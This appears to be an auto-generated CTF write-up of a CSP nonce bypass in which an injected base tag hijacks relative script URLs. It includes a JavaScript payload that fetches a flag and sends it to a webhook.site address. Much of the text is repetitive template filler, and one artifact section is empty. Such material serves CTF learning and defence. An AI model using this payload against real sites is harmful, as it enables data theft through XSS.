# CTF Web - Advanced Client-Side Attacks - CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DFE00CF8377BE951`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#csp-nonce-bypass-via-base-tag-hijacking-bsidessf-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(web-tutorial-2): CSP uses script-src 'nonce-xxx' to restrict script execution to nonced scripts. However, the CSP is missing the base-uri directive. If you can inject HTML before a nonced script that loads from a relative URL, inject a tag to redirect the relative URL to your server.

## Concept

Apply the documented CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- (web-tutorial-2): CSP uses script-src 'nonce-xxx' to restrict script execution to nonced scripts. However, the CSP is missing the base-uri directive. If you can inject HTML before
- CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)

## Tools

python

## Phases

### analysis: Recognize CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)

(web-tutorial-2): CSP uses script-src 'nonce-xxx' to restrict script execution to nonced scripts. However, the CSP is missing the base-uri directive. If you can inject HTML before a nonced script that loads from a relative URL, inject a tag to redirect the relative URL to your server.

### exploitation: CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)

Apply the documented csp nonce bypass via base tag hijacking (bsidessf 2026) technique with challenge-specific parameters and inspect the result.

**Expected:** Content-Security-Policy: script-src 'nonce-abc123'; default-src 'self'

### analysis: CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026) (implementation 2)

Apply the documented csp nonce bypass via base tag hijacking (bsidessf 2026) technique with challenge-specific parameters and inspect the result.

Documented artifact:

### analysis: CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026) (implementation 3)

Apply the documented csp nonce bypass via base tag hijacking (bsidessf 2026) technique with challenge-specific parameters and inspect the result.

```python
# Host malicious test.js on attacker server
# test.js content:
"""
fetch('/api/flag')
  .then(r => r.text())
  .then(f => fetch('https://webhook.site/YOUR_ID?flag=' + encodeURIComponent(f)));
"""
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#csp-nonce-bypass-via-base-tag-hijacking-bsidessf-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
